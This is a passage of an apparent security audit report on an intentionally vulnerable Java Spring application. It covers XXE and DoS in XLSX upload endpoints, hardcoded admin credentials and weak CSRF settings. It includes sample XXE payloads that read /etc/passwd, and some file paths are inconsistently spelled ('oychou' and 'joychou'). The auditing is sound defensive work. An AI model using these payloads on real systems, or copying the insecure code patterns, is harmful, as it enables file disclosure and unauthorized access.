- **Explanation**: The uploaded file is fully attacker-controlled and is handed straight to `XSSFWorkbook`, which internally parses the OOXML (`.xlsx`) package with an XML parser that resolves external entities (the code comment itself acknowledges POI ≤ 3.10 is vulnerable, and the file's own header states the fix is POI ≥ 3.15). An attacker can upload a crafted `.xlsx` whose `xl/workbook.xml` or other part contains a DOCTYPE with an external entity, e.g.:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<worksheet><sheetData><row><c t="inlineStr"><is><t>&xxe;</t></is></c></row></sheetData></worksheet>
```
The resolved entity value is written into the cell and then returned in the HTTP response body (`sbResult.toString()`), so local file disclosure (and, if entity resolution permits network access, SSRF/out-of-band exfiltration via parameter entities) is directly observable by the attacker. The endpoint is unauthenticated and reachable at `POST /ooxml/readxlsx`. Fix: upgrade `poi-ooxml` to ≥ 3.15 (ideally ≥ 5.x) and/or disable DTD/external entity resolution on the underlying `XMLHelper`/`SAXParserFactory` used by POI.

### [MEDIUM] Uncontrolled resource consumption (XML entity expansion / zip bomb DoS) on untrusted upload
- **File**: `src/main/java/org/oychou/controller/othervulns/ooxmlXXE.java:45-46`
- **CWE**: CWE-400
- **Evidence**:
```java
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The multipart upload is parsed without any size limit, type validation, or timeout, and the file content is expanded by POI's XML parser. A maliciously crafted `.xlsx` containing a "billion laughs" style nested entity definition (or a highly compressed zip bomb) causes exponential memory/CPU consumption during parsing, exhausting the server's heap and threads and denying service to the application. The file's own documentation notes that POI ≤ 3.14 is also vulnerable to this DoS variant. Additionally, `MultipartFile file` is accepted with no content-type/size checks at all, so any anonymous client can trigger the expensive parse repeatedly. Mitigate by enforcing a maximum upload size (`spring.servlet.multipart.max-file-size`), validating the extension/content type, and upgrading POI.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) injection when parsing user-supplied XLSX with vulnerable xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping("/readxlsx")
    public void xllx_streamer_xxe(MultipartFile file) throws IOException {
        StreamingReader.builder().open(file.getInputStream());
    }
```
- **Explanation**: The endpoint accepts an arbitrary multipart upload and hands the raw stream directly to `com.monitorjbl.xlsx.StreamingReader`, whose XLSX reader (versions < 2.1.0, as noted in the file's own comment "Fix: update xlsx-streamer to 2.1.0 or above") parses the embedded OOXML parts with a `DocumentBuilderFactory`/`XMLInputFactory` that does not disable DTDs and external entities. An attacker can upload a crafted `.xlsx` whose `xl/workbook.xml` (or any other part) contains a DOCTYPE with an external entity, e.g.:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<workbook><sheets><sheet name="&xxe;"/></sheets></workbook>
```

Because the entity is expanded during parsing, the attacker can read local files on the server (configuration, credentials, keys), perform SSRF to internal services, or cause a billion-laughs DoS via internal entity expansion. The upload is unauthenticated and there is no content-type/size validation of the archive before parsing. The same unsafe parsing pattern is repeated in the `main` helper at line 41. Remediation: upgrade `xlsx-streamer` to ≥ 2.1.0 (which disables external entities) and/or pre-validate the uploaded archive and configure the underlying XML parser with `disallow-doctype-decl`/external entity resolution disabled.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded default credentials for in-memory users (plaintext passwords)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112`
- **CWE**: CWE-798
- **Evidence**:
```java
    @Autowired
    public void configureGlobal(AuthenticationManagerBuilder auth) throws Exception {
        auth
                .inMemoryAuthentication()
                .withUser("joychou").password("joychou123").roles("USER").and()
                .withUser("admin").password("admin123").roles("USER", "ADMIN");
    }
```
- **Explanation**: Two accounts with fixed, source-code-embedded passwords are registered, including an account with the `ADMIN` role. Anyone with access to the repository, the built artifact, or a decompiled JAR obtains valid credentials for the administrative account. In addition, no `PasswordEncoder` is configured, so the passwords are stored and compared in clear text (Spring Security only logs a warning and falls back to `{noop}`-style comparison), which also means the credentials are recoverable from memory dumps or heap dumps. These accounts are the only authentication source in the application, so they grant full access to every endpoint protected by `anyRequest().authenticated()`, including the `ADMIN`-only functionality. Credentials must be externalized (e.g. injected from a secret store / environment) and hashed with a `BCryptPasswordEncoder`.

### [MEDIUM] CSRF protection limited to a single HTTP method, disabled by default
- **File**: `src/main/java/org/oychou/security/WebSecurityConfig.java:42`
- **CWE**: CWE-352
- **Evidence**:
```java
    @Value("${joychou.security.csrf.method}")
    private String[] csrfMethod = {"POST"};
    ...
                HashSet<String> allowedMethods = new HashSet<>(Arrays.asList(csrfMethod));
                // return false表示不校验csrf
                if (!csrfEnabled) {
                    return false;
                }
                return allowedMethods.contains(request.getMethod());
```
```java
        http.csrf()
                .requireCsrfProtectionMatcher(csrfRequestMatcher)
                .ignoringAntMatchers(csrfExcludeUrl)
                .csrfTokenRepository(new CookieCsrfTokenRepository());
```
- **Explanation**: `requireCsrfProtectionMatcher` restricts CSRF token validation to the methods listed in `csrfMethod`, which defaults to `POST` only. Any state-changing request issued with another verb (`PUT`, `DELETE`, `PATCH`, and also `GET` handlers that mutate state) is matched by the request matcher returning `false`, so Spring Security skips CSRF validation for it entirely. An attacker can therefore host a page that auto-submits a cross-site `PUT`/`DELETE` request to the victim application; because the browser attaches the session cookie automatically and no CSRF token is demanded, the request succeeds with the victim's privileges. Furthermore, `csrfEnabled` defaults to `false`, so unless the property is explicitly set to `true` in the deployment configuration, CSRF protection is completely disabled for every endpoint, allowing classic cross-site form-based CSRF against the `POST` endpoints as well. CSRF protection should either be enabled unconditionally or the matcher should cover all state-changing methods (`POST`, `PUT`, `DELETE`, `PATCH`), and the default for `csrfEnabled` should be `true`.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
